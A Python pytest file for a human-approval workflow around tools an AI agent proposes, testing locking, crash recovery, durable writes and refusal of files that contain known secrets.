    assert not installed(engine).exists() and engine.store.agent_tool("mine") is None
    assert engine.tools["mine"].layer == "repo" and engine.tools["mine"].error is None
    assert engine.tools["mine"].off == "turned off by hand"    # that row is the repo tool's now


def test_remove_tolerates_a_folder_already_gone(engine):
    approved(engine)
    shutil.rmtree(installed(engine))
    assert engine.reload_tools()["ok"] and engine.tools["mine"].error
    engine.proposals.remove("mine", "page", NOW)
    assert "mine" not in engine.tools and engine.store.agent_tool("mine") is None


def test_a_run_never_checks_a_folder_while_an_approve_has_it_half_swapped(engine):
    import threading
    approved(engine)
    tool = engine.tools["mine"]
    done = threading.Event()
    with engine._lock:    # what Approve and Remove hold while the folder and the row change
        thread = threading.Thread(target=lambda: (engine._verify_agent_tool(tool), done.set()))
        thread.start()
        assert not done.wait(0.3)    # the check waits for them
    assert done.wait(5)
    thread.join()


@pytest.mark.parametrize("tap", ["approve", "remove"])
def test_approve_and_remove_change_no_folder_while_the_engine_lock_is_held(engine, tap):
    """A run checks its tool's folder under that lock: one that saw it half swapped would mark the tool broken."""
    import threading
    approved(engine)
    made = propose(engine, files={**FILES, "extra": "more\n"})
    before = folder_digest(installed(engine))
    decide = {"approve": lambda: engine.proposals.approve(made["proposal"], "page", NOW),
              "remove": lambda: engine.proposals.remove("mine", "page", NOW)}[tap]
    with engine._lock:
        thread = threading.Thread(target=decide)
        thread.start()
        thread.join(0.3)
        assert installed(engine).exists() and folder_digest(installed(engine)) == before
    thread.join(10)
    assert not thread.is_alive()
    assert engine.store.agent_tool("mine") is None if tap == "remove" else (installed(engine) / "extra").exists()


def test_remove_clears_a_folder_nobody_approved(engine):
    make_tool(engine.config.agent_tools_dir, "stray", CARD, RUN)
    assert engine.reload_tools()["ok"] and engine.tools["stray"].error == toolspec.UNAPPROVED
    engine.proposals.remove("stray", "page", NOW)
    assert "stray" not in engine.tools and not installed(engine, "stray").exists()


def test_an_approved_again_tool_after_removal_reads_as_new(engine):
    approved(engine)
    engine.proposals.remove("mine", "page", NOW)
    made = propose(engine)
    assert engine.store.case(made["case"])["title"] == "Claude wrote a tool: mine"
    review = review_of(engine, made)
    assert review["new"] is True and review["diff"] == ""


def test_the_parent_is_told_outside_the_engine_lock(engine, fake, monkeypatch):
    cid = engine.cases.open_ask("x", NOW)
    seen = []

    def watched(case_id, text, now, *, tapped=False):
        seen.append((engine._lock._is_owned(), engine.cases._lock._is_owned()))
    monkeypatch.setattr(engine.agent, "tell", watched)
    engine.proposals.approve(propose(engine, "one", parent=cid)["proposal"], "page", NOW)
    engine.proposals.reject(propose(engine, "two", parent=cid)["proposal"], "", "page", NOW)
    engine.dismiss_case(propose(engine, "three", parent=cid)["case"], NOW)
    assert seen == [(False, False)] * 3


# -- start and thinning

def _crash_between_renames(engine):
    approved(engine)
    made = propose(engine, files={**FILES, "extra": "x\n"})
    root = engine.config.agent_tools_dir
    os.rename(root / "mine", root / ".old-mine")
    os.rename(frozen(engine, made), root / ".new-mine")
    return made


def test_recover_after_a_crash_between_renames(engine):
    _crash_between_renames(engine)
    assert engine.reload_tools()["ok"] and engine.tools["mine"].error    # a tool absent at load is broken until then
    engine.proposals.recover()
    root = engine.config.agent_tools_dir
    assert sorted(p.name for p in root.iterdir()) == ["mine"]
    assert not (root / "mine" / "extra").exists()
    assert engine.tools["mine"].error is None    # it reloaded


def _crashed_approve(engine, made, steps):
    """An Approve that got as far as `steps` of: the marker and install, the row, the swap and state; then the process died."""
    p = engine.proposals
    row = engine.store.proposal(made["proposal"])
    (engine.config.proposals_dir / (".approving-%d" % row["id"])).write_text(json.dumps({"who": "page", "at": NOW + 7}))
    p._install(row)
    if steps >= 2:
        engine.store.set_agent_tool(row["name"], row["digest"], "page", NOW + 7, row["case_id"], row["id"])
    if steps >= 3:
        engine.set_tool_off("updates", "replaced by mine", "page", NOW + 7, replaced_by="mine")
        engine.store.update_proposal(row["id"], state="approved", decided=NOW + 7, who="page")


@pytest.mark.parametrize("steps", [1, 2, 3])
def test_a_crash_during_approve_is_finished_at_start(engine, steps):
    approved(engine, replaces=["updates"])
    engine.proposals.remove("mine", "page", NOW)    # the swap is undone: a clean start for the crash below
    made = propose(engine, replaces=["updates"])
    _crashed_approve(engine, made, steps)
    engine.proposals.recover()
    row = engine.store.proposal(made["proposal"])
    assert row["state"] == "approved" and row["who"] == "page" and row["decided"] == NOW + 7
    assert engine.store.agent_tool("mine")["proposal_id"] == made["proposal"]
    assert engine.tools["updates"].off == "replaced by mine" and engine.tools["mine"].error is None
    case = engine.store.case(made["case"])
    assert case["closed"] is not None and case["close_reason"] == "approved"
    assert sorted(p.name for p in engine.config.agent_tools_dir.iterdir()) == ["mine"]
    assert [p.name for p in engine.config.proposals_dir.iterdir() if p.name.startswith(".")] == []
    with pytest.raises(PermissionError):    # a later Reject can't undo it
        engine.proposals.reject(made["proposal"], "", "page", NOW + 9)


def test_an_approve_cut_before_its_record_is_finished_at_start_with_who_tapped_and_when(engine, monkeypatch):
    """With the marker Approve writes itself; the tests around this one write it by hand."""
    made = propose(engine)

    def cut(*a):
        raise SystemExit("cut")
    monkeypatch.setattr(engine.proposals, "_finish", cut)
    with pytest.raises(SystemExit):
        engine.proposals.approve(made["proposal"], "page", NOW + 7)
    monkeypatch.undo()
    engine.proposals.recover()
    row = engine.store.proposal(made["proposal"])
    assert (row["state"], row["who"], row["decided"]) == ("approved", "page", NOW + 7)
    assert engine.tools["mine"].error is None


def test_a_recovered_approve_tells_the_parent_once_the_agent_runs(engine, fake):
    cid = parent_case(engine, fake)
    made = propose(engine, parent=cid)
    _crashed_approve(engine, made, 1)
    finished = engine.proposals.recover()
    assert [r["id"] for r in finished] == [made["proposal"]]
    assert len(fake.spawns()) == 1    # recover itself says nothing: the agent isn't started then
    engine.proposals.tell_approved(finished, NOW + 9)
    text, mode = told(engine, fake, cid)
    assert text == tool_verdict_message("mine", True, "")
    other = propose(engine, "other")    # an Approve of a proposal with no parent: nothing to tell
    _crashed_approve(engine, other, 1)
    assert [r["id"] for r in engine.proposals.recover()] == [other["proposal"]]
    engine.proposals.tell_approved([], NOW)


def test_a_copy_that_cant_be_frozen_leaves_no_open_proposal(engine, monkeypatch):
    real = os.rename

    def refuse(src, dst, *a, **k):
        if os.path.basename(str(src)).startswith(".new-"):
            raise PermissionError("read-only")
        return real(src, dst, *a, **k)
    monkeypatch.setattr(os, "rename", refuse)
    with pytest.raises(ProposalRefused):
        propose(engine)
    assert [p["state"] for p in engine.store.proposals()] == ["replaced"] and engine.store.cases(limit=10) == []


def test_a_propose_with_no_place_for_the_copy_says_so(engine):
    engine.config.proposals_dir.write_text("a file where the folder should be\n")
    with pytest.raises(ProposalRefused, match="can't freeze mine: "):
        propose(engine)


def test_a_name_too_long_for_a_file_is_refused_in_the_file_systems_own_words(engine):
    with pytest.raises(ProposalRefused, match="can't freeze mine: .*File name too long"):
        propose(engine, files={**FILES, "x" * 256: "x\n"})
    assert engine.store.proposals() == [] and copies(engine) == []


def test_an_old_copy_under_a_number_given_again_is_replaced(engine):
    """A database restored from a backup counts on from a number whose folder is still there."""
    old = engine.config.proposals_dir / "1" / "lib"
    old.mkdir(parents=True)
    (old / "old").write_text("an old one's\n")
    made = propose(engine)
    assert made["proposal"] == 1 and sorted(f["path"] for f in review_of(engine, made)["files"]) == sorted(FILES)


def test_recover_gives_back_the_old_version_and_leaves_the_proposal_open_when_the_crash_was_between_the_renames(engine):
    approved(engine)
    made = propose(engine, files={**FILES, "extra": "x\n"})
    root = engine.config.agent_tools_dir
    (engine.config.proposals_dir / (".approving-%d" % made["proposal"])).write_text('{"who": "page", "at": 1}')
    os.rename(root / "mine", root / ".old-mine")
    engine.proposals.recover()
    assert sorted(p.name for p in root.iterdir()) == ["mine"] and not (root / "mine" / "extra").exists()
    assert engine.store.proposal(made["proposal"])["state"] == "open"
    assert engine.store.case(made["case"])["closed"] is None
    assert not [p for p in engine.config.proposals_dir.iterdir() if p.name.startswith(".approving-")]


def test_an_open_proposal_with_the_installed_content_is_not_approved_by_a_restart(engine):
    approved(engine)
    again = propose(engine)    # the very same files, proposed again: nobody tapped
    engine.proposals.recover()
    assert engine.store.proposal(again["proposal"])["state"] == "open"
    assert engine.store.case(again["case"])["closed"] is None


def test_a_half_written_marker_is_dropped(engine):
    made = propose(engine)
    marker = engine.config.proposals_dir / (".approving-%d" % made["proposal"])
    marker.write_text('{"who": ')
    engine.proposals.recover()
    assert not marker.exists() and engine.store.proposal(made["proposal"])["state"] == "open"


def test_a_refused_approve_leaves_no_marker(engine):
    made = propose(engine)
    (frozen(engine, made) / "run").write_text("#!/bin/sh\nchanged\n")
    with pytest.raises(ProposalRefused):
        engine.proposals.approve(made["proposal"], "page", NOW)
    assert not [p for p in engine.config.proposals_dir.iterdir() if p.name.startswith(".approving-")]


def test_recover_drops_what_a_crash_left_beside_a_live_tool(engine):
    made = approved(engine)
    root = engine.config.agent_tools_dir
    (root / ".old-mine").mkdir()
    (root / ".new-mine").mkdir()
    (root / ".new-other").mkdir()
    (engine.config.proposals_dir / ".new-abc").mkdir()
    engine.proposals.recover()
    assert sorted(p.name for p in root.iterdir()) == ["mine"]
    assert not (engine.config.proposals_dir / ".new-abc").exists()
    assert frozen(engine, made).exists()    # the frozen copies stay: an open one's approval, the pages and the diffs


def test_a_recovery_that_cant_delete_says_so_and_goes_on(engine, monkeypatch, capsys):
    """It runs bare at the daemon's start: raising would keep the daemon from starting."""
    approved(engine)
    (engine.config.agent_tools_dir / ".new-mine").mkdir()

    def busy(path):
        raise OSError(16, "Device or resource busy")
    monkeypatch.setattr(proposals, "_remove", busy)
    assert engine.proposals.recover() == []
    assert "recovering the agent tools: " in capsys.readouterr().err


def test_recover_with_no_folders_does_nothing(engine):
    engine.proposals.recover()


def test_thin_keeps_the_current_approved_copy(engine):
    first = approved(engine)
    second = approved(engine, files={**FILES, "extra": "x\n"})
    rejected = propose(engine, "other")
    engine.proposals.reject(rejected["proposal"], "", "page", NOW)
    still_open = propose(engine, "third")
    day = 86400
    engine.proposals.thin(NOW + KEEP_S - day)
    assert frozen(engine, first).exists() and frozen(engine, rejected).exists()
    engine.proposals.thin(NOW + KEEP_S + day)
    assert not frozen(engine, first).exists() and not frozen(engine, rejected).exists()
    assert frozen(engine, second).exists()    # the current approved one
    assert frozen(engine, still_open).exists()    # nobody decided yet
    review = review_of(engine, rejected)    # a thinned proposal still reads
    assert review["files"] == [] and review["state"] == "rejected" and "gone" in review["words"][-1]


def test_a_decided_proposal_keeps_its_frozen_copy_as_long_as_its_case(engine):
    """A month after Reject the case is still there, and so is the copy its page reads: the files still show."""
    assert KEEP_S == CASES_KEEP_S
    rejected = propose(engine, "other")
    engine.proposals.reject(rejected["proposal"], "", "page", NOW)
    engine.proposals.thin(NOW + 31 * 86400)
    assert frozen(engine, rejected).exists()
    review = review_of(engine, rejected)
    assert review["files"] and not [w for w in review["words"] if "gone" in w]


def test_a_security_case_left_by_a_tool_gone_off_keeps_dismiss_past_30_days(engine):
    case = _pushed_new_listener(engine)
    engine.set_tool_off("security", "noisy", "cli", engine.clock.t)
    finding = engine.store.case(case["id"])["finding_id"]
    engine.clock.t += 31 * 86400
    engine.store.thin(engine.clock.t)
    assert engine.store.finding(finding) is not None
    assert "dismiss" in engine.cases.taps(engine.store.case(case["id"]))
    assert engine.cases.dismiss(case["id"], engine.clock.t) is True
    assert engine.status(engine.clock.t)["verdict"]["need_you"] == 0
    engine.store.thin(engine.clock.t + 1)
    assert engine.store.finding(finding) is None    # it goes with what it stayed for


def test_a_tool_back_with_the_item_gone_keeps_dismiss_past_30_days(engine):
    case = _pushed_new_listener(engine)
    engine.set_tool_off("security", "noisy", "cli", engine.clock.t)
    engine.set_tool_on("security", engine.clock.t)
    for _ in range(3):
        feed_kind(engine, "security", "hub", SEC, [COCKPIT, HTTP])    # the listener has gone meanwhile
    engine.clock.t += 31 * 86400
    engine.store.thin(engine.clock.t)
    assert "dismiss" in engine.cases.taps(engine.store.case(case["id"]))


SECRET = "Mn5Bv7Cx9Zl1Kj3Hg6Fd"    # made up, key-shaped


def test_a_file_holding_a_secret_is_refused_naming_its_file_and_line(engine):
    engine.config.tokens["madeup"] = SECRET
    lines = ["#!/usr/bin/env python3"] + ["# line %d" % n for n in range(2, 7)] + ["KEY = %r" % SECRET, "print(KEY)", ""]
    with pytest.raises(ValueError) as e:
        propose(engine, files={**FILES, "run": "\n".join(lines)})
    assert str(e.value).startswith("run line 7 holds what reads as a secret") and SECRET not in str(e.value)
    assert engine.store.proposals() == [] and copies(engine) == []


def test_a_private_key_block_in_a_file_is_refused_and_code_naming_a_password_passes(engine):
    import hk_secret_corpus as corpus
    with pytest.raises(ValueError, match=r"lib/help.txt line 3 holds what reads as a secret"):
        propose(engine, files={**FILES, "lib/help.txt": "a key:\n" + corpus.PEM})
    assert engine.store.proposals() == []
    run = RUN + "\ntoken = read_token(path)\npassword = os.environ['APP_PASSWORD']\n"
    assert propose(engine, files={**FILES, "run": run})["proposal"]


def test_approve_checks_for_secrets_again_so_a_key_added_since_the_propose_is_not_installed(engine):
    made = propose(engine, files={**FILES, "run": RUN + "\nENDPOINT = 'https://api.example.net/v2/zq8wxy7vut6srp5o'\n"})
    engine.config.tokens["later"] = "zq8wxy7vut6srp5o"    # joins the known set after the review began
    with pytest.raises(ProposalRefused) as e:
        engine.proposals.approve(made["proposal"], "page", NOW + 1)
    assert "run line " in str(e.value) and "holds what reads as a secret" in str(e.value) and "zq8wxy7" not in str(e.value)
    assert engine.store.proposal(made["proposal"])["state"] == "open" and not installed(engine).exists()
    del engine.config.tokens["later"]    # the key is gone from the set: the same proposal approves
    assert engine.proposals.approve(made["proposal"], "page", NOW + 2)["tool"] == "mine"


def test_a_secret_in_a_files_path_or_the_tools_name_is_refused_at_propose_and_at_approve(engine):
    engine.config.tokens["madeup"] = "zq8wxy7vut6srp5o"
    with pytest.raises(ValueError, match=r"file 4's path holds what reads as a secret") as e:
        propose(engine, files={**FILES, "lib/zq8wxy7vut6srp5o.txt": "help\n"})
    assert "zq8wxy7" not in str(e.value)
    with pytest.raises(ValueError, match=r"the name holds what reads as a secret"):
        propose(engine, name="zq8wxy7vut6srp5o")
    assert engine.store.proposals() == []
    del engine.config.tokens["madeup"]
    made = propose(engine, name="myapp-tool")
    engine.config.tokens["later"] = "myapp-tool"
    with pytest.raises(ProposalRefused, match=r"the name holds what reads as a secret"):
        engine.proposals.approve(made["proposal"], "page", NOW + 1)
    made2 = propose(engine, name="other", files={**FILES, "lib/zq8wxy7vut6srp5o.txt": "help\n"})
    engine.config.tokens["later"] = "zq8wxy7vut6srp5o"
    with pytest.raises(ProposalRefused, match=r"file \d+'s path holds what reads as a secret"):
        engine.proposals.approve(made2["proposal"], "page", NOW + 2)


# -- durable writes: XFS gives write-temp-then-rename no order, so the data is fsynced first (hkcore.durable)

def _fsynced_before(events, at):
    return {e[1] for e in events[:at] if e[0] == "fsync"}


def test_a_freeze_syncs_every_file_and_folder_before_the_rename_and_the_parent_after(engine, monkeypatch):
    events = record_syncs(monkeypatch)
    made = propose(engine)
    root = os.path.realpath(engine.config.proposals_dir)
    at = next(i for i, e in enumerate(events) if e[0] == "rename")
    assert events[at][2] == os.path.join(root, str(made["proposal"]))
    written = tree_paths(frozen(engine, made))    # run, tool.toml, lib/help.txt, lib, and the folder itself
    assert len(written) == 5
    assert {p.replace(events[at][2], events[at][1]) for p in written} <= _fsynced_before(events, at)
    assert events[at + 1:] == [("fsync", root)]


def test_an_approve_has_its_marker_on_disk_before_the_install_starts(engine, monkeypatch):
    made = propose(engine)
    events = record_syncs(monkeypatch)
    engine.proposals.approve(made["proposal"], "page", NOW + 1)
    proposals = os.path.realpath(engine.config.proposals_dir)
    tools = os.path.realpath(engine.config.agent_tools_dir)
    marker = os.path.join(proposals, ".approving-%d" % made["proposal"])
    assert events[:2] == [("fsync", marker), ("fsync", proposals)]
    at = next(i for i, e in enumerate(events) if e[0] == "rename")
    assert events[at] == ("rename", os.path.join(tools, ".new-mine"), os.path.join(tools, "mine"))
    installed_files = tree_paths(installed(engine))
    assert len(installed_files) == 5
    assert {p.replace(os.path.join(tools, "mine"), os.path.join(tools, ".new-mine")) for p in installed_files} \
        <= _fsynced_before(events, at)
    assert events[at + 1:] == [("fsync", tools)]


def test_replacing_an_installed_tool_syncs_the_folder_after_each_rename(engine, monkeypatch):
    approved(engine)
    made = propose(engine, files={**FILES, "extra": "x\n"})
    events = record_syncs(monkeypatch)
    engine.proposals.approve(made["proposal"], "page", NOW + 1)
    tools = os.path.realpath(engine.config.agent_tools_dir)
    names = [(e[0], os.path.basename(e[1]), os.path.basename(e[2]) if e[0] == "rename" else None) for e in events
             if e[0] == "rename" or e[1] == tools]
    assert names == [("rename", "mine", ".old-mine"), ("fsync", "agent-tools", None),
                     ("rename", ".new-mine", "mine"), ("fsync", "agent-tools", None)]


def test_a_recovered_swap_syncs_the_folder_after_the_rename_back(engine, monkeypatch):
    _crash_between_renames(engine)
    events = record_syncs(monkeypatch)
    engine.proposals.recover()
    tools = os.path.realpath(engine.config.agent_tools_dir)
    assert events[:2] == [("rename", os.path.join(tools, ".old-mine"), os.path.join(tools, "mine")),
                          ("fsync", tools)]


def test_an_approve_whose_folder_fsync_fails_after_the_swap_installs_and_records_it(engine, monkeypatch):
    """N42 (the final review's probe): replacing an installed tool, the agent tools folder's fsync fails with EIO after
    the second rename (a disk going bad). The new version was already live, so the approve must go on and record it:
    it answered EEXIST (.old-mine -> mine), left the new version live under the old row's digest (TAMPERED) and the
    proposal open."""
    import errno
    from hkcore import toolspec
    approved(engine)
    made = propose(engine, files={**FILES, "extra": "x\n"})
    tools = os.path.realpath(engine.config.agent_tools_dir)
    real_fsync, real_rename, renames = os.fsync, os.rename, []

    def rename(src, dst, **k):
        renames.append((src, dst))
        return real_rename(src, dst, **k)

    def fsync(fd):
        if os.path.realpath("/proc/self/fd/%d" % fd) == tools and len(renames) >= 2:
            raise OSError(errno.EIO, "Input/output error")
        return real_fsync(fd)
    monkeypatch.setattr(os, "rename", rename)
    monkeypatch.setattr(os, "fsync", fsync)
    engine.proposals.approve(made["proposal"], "page", NOW + 2)
    monkeypatch.setattr(os, "fsync", real_fsync)
    assert sorted(os.listdir(tools)) == ["mine"]
    assert engine.store.proposal(made["proposal"])["state"] != "open"
    assert toolspec.digest_matches(os.path.join(tools, "mine"), engine.store.agent_tool("mine")["digest"])
    assert os.path.exists(os.path.join(tools, "mine", "extra"))

